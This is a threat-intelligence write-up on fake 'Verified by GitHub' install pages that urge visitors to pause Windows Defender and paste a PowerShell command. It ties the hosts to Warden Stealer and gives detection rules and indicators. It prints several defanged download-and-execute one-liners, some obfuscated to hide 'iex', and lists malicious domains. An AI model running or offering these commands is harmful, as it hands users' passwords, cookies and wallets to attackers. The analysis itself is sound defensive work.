# Fake "Verified by GitHub" Install Pages Tell Visitors to Pause Defender and Paste a PowerShell Command

Category: infrastructure-setup-patterns  
Published: 2026-12-26  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/fake-github-install-pages

The GitHub repositories in this case offer things like a video editor, a game cheat or a Windows activator, and the README usually holds a button and no command. The button opens a `github.io` page. On 10 of the 35 repositories that page wears a "Verified by GitHub" badge, tells you to pause Windows Defender, and gives you a PowerShell line to paste. On the other 25 it sends you on to a download host.

One of those hosts, `gerhodd[.]com`, is on the list of Warden Stealer servers that Gen Digital published in October 2026. Warden Stealer is a rented program that takes saved passwords, cookies and crypto wallets. I did not fetch any of the scripts or downloads, so what they deliver today is not confirmed.

![diagram from a github readme to an encoded page and then to script hosts or download hosts](images/4dea04bdd87d.png)

*The route from the README to the hosts\, with the repositories counted by their page on 2026\-12\-26 UTC*

## The lure

The repositories were created between 2026-08-19 and 2026-12-09, and nearly all of them had a new commit on 2026-12-25 or 2026-12-26. The names cover paid design programs, game cheats, a Windows activator and also harmless subjects, such as a recipe planner or an ear training app. 15 of them have 40 stars or more, and stars can be bought or faked, so they say nothing about real users.

The README is long and tidy. In the newer ones a heading such as "PowerShell Setup Button" or "PowerShell Quick Install" stands above a picture of a button, and the requirements say "Administrator, not required". In 33 of the 35 a scanner that looks for a command in the README finds none. The other two print one, `iex(irm 'hxxps://activation-gateway[.]cc/update/ps-activator')`, and also advise you to turn off real-time protection.

## The page

The page file on GitHub is almost all encoded text. The text is cut into numbered pieces in hidden elements, and a short script joins them, decodes them with a key and writes the result over the page. Your browser shows a finished page, while a search through the file finds neither the command nor the host.

Decoded, the command page looks like this.

![redrawn install page with a false verified badge\, steps to pause defender and a powershell command](images/1f3d73ee4177.png)

*The command page redrawn from its decoded text\, with the names removed\. \(1\) The false badge\. \(2\) The advice to pause Defender\. \(3\) The command*

The badge and the numbers beside it are plain text in the page. GitHub does not verify pages like this. On six of these pages the release date still reads `[RELEASE_DATE]`, a gap in the template that nobody filled in.

These are the forms of the command, with the hosts defanged:

```
(irm 'hxxps://chilymove[.]net/hex/activation' -TimeoutSec 45)|&('i'+'e'+'x')
(irm 'hxxps://hidread[.]net/hex/ps-script' -TimeoutSec 45)|&('i'+'e'+'x')
iex(irm 'hxxps://key-gateway[.]cc/latest/ps')
irm "hxxps://license-gateway[.]cc/update/ps-release" | &(gcm i*x)
iex(irm 'hxxps://activation-pro[.]cc/installation/powershell-activator')
```

All of them download a script and run it at once. `'i'+'e'+'x'` and `gcm i*x` are two ways to call `iex`, the PowerShell command that runs text as code, without writing the word. Two pages name a second host, `activation-full[.]cc`, in the version of the command for the older command prompt.

## Redirects

The other pages show a countdown, "Redirecting in 5 seconds", and then open a download host. One copies the look of a GitHub release page instead, with a "Download Release" button.

| Host | Repositories | Kind of page |
|---|---|---|
| `activation-tunel[.]xyz` | 14 | countdown and redirect |
| `gerhodd[.]com` | 7 | countdown and redirect, copy of a GitHub release page |
| `key-gateway[.]cc` | 3 | shows a command |
| `release-activator[.]xyz` | 3 | countdown and redirect |
| `chilymove[.]net` | 3 | shows a command |
| `license-gateway[.]cc` | 2 | shows a command |
| `hidread[.]net` | 1 | shows a command |
| `activation-pro[.]cc` | 1 | shows a command |
| `unlock-tools[.]org` | 1 | countdown and redirect |

Six of the seven `gerhodd[.]com` pages and four of the 14 `activation-tunel[.]xyz` pages use a subdomain such as `prime87[.]gerhodd[.]com` with a short code behind it, probably to count which lure a visitor came from.

## Infrastructure

### Warden

Three things point to Warden Stealer, and none of them settles it.

- `gerhodd[.]com` is in the server list that Gen Digital published with its analysis of Warden Stealer on 2026-10-08 (GitHub repository gendigitalinc/ioc). The analysis names cracked software and game cheats as ways it spreads, and does not mention GitHub pages.
- Cynet described the pasted commands that lead to Warden on 2026-12-02 ("Warden Stealer Changes Up ClickFix Kits"). The November form there has the same 45 second limit and the same `&('i'+'e'+'x')` as the `chilymove[.]net` and `hidread[.]net` lines here, and an earlier one has a path that starts with `/hex/`. Other people can copy a command, so this shows a shared kit at most.
- The GitHub user R3DPL4N3 took one such repository apart in November 2026 (repository regcool-enhancer-analyse). Versions of its page led to `gerhodd[.]com`, `activation-gateway[.]cc` and `activation-full[.]cc`. The program analysed there is not in Gen's list of files, and the write-up does not name a family.

### The older case

These repositories very likely belong with [github-lure-page-hops](../github-lure-page-hops/). `activation-gateway[.]cc` is a host of that case, and the two READMEs with a command name it. It also used the same path, `/update/ps-release`, as `license-gateway[.]cc` does here. The button of one more README opens the page of a repository that is already listed in that case. Four of the accounts in this case also have a second repository whose page leads to `bot-protect[.]cc` or `verify-node[.]cc`, two more hosts of that case, and the READMEs share headings with many of its December repositories. The page there asks for a human check before it shows a command, and here the command is in the page itself.

### Accounts

The 35 repositories belong to 35 accounts. At least 16 of these accounts have older projects of another kind, such as course work and small websites, some from 2021 to 2023. On one account the front page of a web project from September is now an encoded page that leads to a host of the older case, and the last change there was on 2026-12-12. That fits accounts taken over from their owners, so treat an owner as a possible victim.

## Recap

1. The README has a picture of a button, and in nearly all of them no command.
2. The button opens a `github.io` page, and the text of that page is encoded in the file.
3. The page claims to be verified by GitHub and asks you to pause Windows Defender.
4. You paste a line that downloads a script and runs it, or the page sends you to a download host.
5. One of the hosts is on Gen Digital's list of Warden Stealer servers, and the final program was not seen here.

## Detection

The rows come from the decoded pages and the READMEs. None of the commands was run. The first row catches only the version for the older command prompt, because the other one is pasted into a PowerShell window that is already open. For that one you need script block logging. The proxy row needs a proxy that can read encrypted traffic.

| Where to look | What to look for |
|---|---|
| Process creation | `powershell.exe` started with `-NoProfile -ExecutionPolicy Bypass -Command` and a line that contains `irm` and one of the paths below |
| PowerShell script block logs (event 4104) | `-TimeoutSec 45)` followed by `&('i'+'e'+'x')`, `&(gcm i*x)`, or `iex(irm '` with one of the paths below |
| Web proxy | PowerShell requests for `/hex/activation`, `/hex/ps-script`, `/latest/ps`, `/update/ps-release`, `/update/ps-script`, `/update/ps-activator` or `/installation/powershell-activator` |
| DNS | Any host in the indicator list, and any subdomain of `gerhodd[.]com` or `activation-tunel[.]xyz` |
| Defender logs (event 5001) | Real-time protection switched off shortly before one of the rows above |
| Run box history | `RunMRU` in the registry shows `cmd` when someone followed the second set of steps |
| GitHub Pages files | An `index.html` with a title such as "Screen", "Welcome" or "App", numbered hidden elements and one script that calls `atob` and usually `document.write` |

## Defense

**If you pasted the line**

- Take the computer off the network, and turn Defender back on.
- From another device, change the passwords saved in your browsers and sign out of all sessions. Move crypto funds to a new wallet.
- Treat the computer as compromised and set it up again. The scripts were not read, so there is no list of files to remove.

**For defenders**

- Block the hosts in the indicator list, with their subdomains.
- Manage Defender centrally with tamper protection on, and take away local admin rights where you can, so that people cannot switch it off because a page says so.
- Tell people that GitHub puts no "Verified by GitHub" badge on `github.io` pages, and that a page which asks them to switch off protection first is a warning sign.

**If you own one of these repositories**

- Change your GitHub password, turn on two-factor sign-in, and remove access tokens, SSH keys and apps you do not know. Then delete the repository and check your other projects for a changed `index.html`.

## Unknowns

I read the repositories and the page files and opened none of the hosts. What the scripts do, whether every host leads to the same program and whether that program is Warden Stealer is not known. The tie to Warden rests on other people's reports.

A server that is on a list in October can have another use in December. Nothing here shows who runs the pages, and nobody is named.

The list is not complete. It holds the pages that could be decoded, and the hosts on a page can change with any commit. There is no figure for how many people ran a command.

## Notes

- The `linked_to` column of `indicators.csv` gives the host each page led to on 2026-12-26 UTC. It is empty for the three repositories whose README does not link to their own page.
- `gerhodd[.]com` has two roles, as a download host read from the pages and as a server reported by Gen Digital. That second role was not checked here.
- Subdomains have rows of their own where a page named them.

## Indicators

You can find all 88 indicators for this case in [indicators.csv](indicators.csv).

| Indicator | Type | Role |
| --- | --- | --- |
| `gerhodd[.]com` | domain | lure page download host \| command-and-control host (third-party report) |
| `activation-full[.]cc` | domain | loader script host \| lure page download host |
| `activation-pro[.]cc` | domain | loader script host \| lure page download host |
| `chilymove[.]net` | domain | loader script host \| lure page download host |
| `hidread[.]net` | domain | loader script host \| lure page download host |
| `key-gateway[.]cc` | domain | loader script host \| lure page download host |
| `license-gateway[.]cc` | domain | loader script host \| lure page download host |
| `activation-tunel[.]xyz` | domain | lure page download host |
| `byte13[.]activation-tunel[.]xyz` | domain | lure page download host |
| `orion[.]activation-tunel[.]xyz` | domain | lure page download host |
| `stack[.]activation-tunel[.]xyz` | domain | lure page download host |
| `win[.]activation-tunel[.]xyz` | domain | lure page download host |
| `delta89[.]gerhodd[.]com` | domain | lure page download host |
| `prime[.]gerhodd[.]com` | domain | lure page download host |
| `prime87[.]gerhodd[.]com` | domain | lure page download host |
| `solar[.]gerhodd[.]com` | domain | lure page download host |
| `vega[.]gerhodd[.]com` | domain | lure page download host |
| `win[.]gerhodd[.]com` | domain | lure page download host |
| `release-activator[.]xyz` | domain | lure page download host |
| `unlock-tools[.]org` | domain | lure page download host |
| `activator-release[.]xyz` | domain | lure page download host |
| `giafroge[.]biz` | domain | lure page download host |
| `unlocktool[.]click` | domain | lure page download host |
| `pandoramods[.]top` | domain | lure page download host |
| `sunnyscript[.]top` | domain | lure page download host |
| `release-activation[.]cc` | domain | lure page download host |
| `private-installer[.]cc` | domain | lure page download host |
| `file-loader[.]cc` | domain | lure page download host |
| `activation-suite[.]xyz` | domain | lure page download host |
| `unlock-tool[.]cc` | domain | lure page download host |
| `cdn[.]gateway-activation[.]cc` | domain | loader script host |
| `tunnel-release[.]sbs` | domain | loader script host |
| `tunnel-gateway[.]sbs` | domain | loader script host |
| `file-loader[.]sbs` | domain | loader script host |
| `tunnel-gateway[.]cfd` | domain | loader script host |
| `tunnel-release[.]lol` | domain | loader script host |
| `activation-gate[.]sbs` | domain | loader script host |
| `tunnel-activation[.]cc` | domain | loader script host |
| `activator-tunnel[.]cc` | domain | loader script host |
| `tunnel-release[.]cc` | domain | loader script host |
| `tunnel-latest[.]cc` | domain | loader script host |
| `activation-full[.]sbs` | domain | loader script host |
| `release-activation[.]sbs` | domain | loader script host |
| `license-gateway[.]sbs` | domain | loader script host |
| `tunnel-enable[.]sbs` | domain | loader script host |
| `keyhole-tunnel[.]sbs` | domain | loader script host |
| `gwtunnel[.]sbs` | domain | loader script host |
| `tunnelfiles[.]sbs` | domain | loader script host |
| `pwload[.]sbs` | domain | loader script host |
| `key-release[.]sbs` | domain | loader script host |
| `tunnel-pw[.]sbs` | domain | loader script host |
| `tunnel-silent[.]sbs` | domain | loader script host |
| `tunnel-exec[.]sbs` | domain | loader script host |
| `71chili/logseq-novara-knowledge-vault` | GitHub repository | lure repository |
| `A188-ux/warframe-solvian` | GitHub repository | lure repository |
| `AnjaliShaw12/darktable-merlorin` | GitHub repository | lure repository |
| `Atharv919697/skill-forge` | GitHub repository | lure repository |
| `Divyanshu1969/filmora-license-short-video-studio` | GitHub repository | lure repository |
| `Ecleanhue/terraria-coop-free-boss-rush` | GitHub repository | lure repository |
| `Evans-Lusungu/supabase-guide-first-app-backend` | GitHub repository | lure repository |
| `Liligeometry/valorant-falan` | GitHub repository | lure repository |
| `MoonXd2/cookdiary` | GitHub repository | lure repository |
| `Redostart/valheim-server-startup-remedy` | GitHub repository | lure repository |
| `Samywilsonh/autodesk-cfd-desktop` | GitHub repository | lure repository |
| `SwagatikaD/freecad-orvorin` | GitHub repository | lure repository |
| `Teja2260/pc-inspector-file-recovery` | GitHub repository | lure repository |
| `apollen27983/torch-forge` | GitHub repository | lure repository |
| `bientoel-ctrl/substance-3d-painter-tacelan` | GitHub repository | lure repository |
| `burakalakesh/silver-rpg-archive` | GitHub repository | lure repository |
| `enrickvv/valheim-coop-ledelan` | GitHub repository | lure repository |
| `king68-hub/warzone-aimbot-esp-tracker` | GitHub repository | lure repository |
| `kirtiiii14-oss/dlss-swap` | GitHub repository | lure repository |
| `mahirajmeri10-lab/Mistfall-Sovereign-Protocol` | GitHub repository | lure repository |
| `malihaafzal927droid/wardogs-assistent-cheat` | GitHub repository | lure repository |
| `mdfaisalamanullah/r-e-p-o-bepinex-host-mod-menu-nodemar` | GitHub repository | lure repository |
| `mindspaceapp/team-fortress-2-kalelan` | GitHub repository | lure repository |
| `mobilelegendsak47-sketch/xeno-bootstrapper-v1-60-direct-desktop-tabalan` | GitHub repository | lure repository |
| `ndvuuuu/antfs-wire-go` | GitHub repository | lure repository |
| `nicorodx/xeno-roblox-desktop-enhancer` | GitHub repository | lure repository |
| `openartem2000-dev/windows-activation-automation` | GitHub repository | lure repository |
| `peradmagroup/HitFilm-VFX-Workflow-Guide` | GitHub repository | lure repository |
| `seinz100754-eng/vt-warden` | GitHub repository | lure repository |
| `shelot2004/Ear-Training-Companion` | GitHub repository | lure repository |
| `suryaprakashreddy9696/deadlock-aimbot-esp` | GitHub repository | lure repository |
| `towojma123/Xara-Designer-Pro-Vector-Suite` | GitHub repository | lure repository |
| `usa4400/cookdiary` | GitHub repository | lure repository |
| `vccodemaster8835/learning-play-framework` | GitHub repository | lure repository |
| `yukifitia-ui/youtube-userscript-focus-mode` | GitHub repository | lure repository |
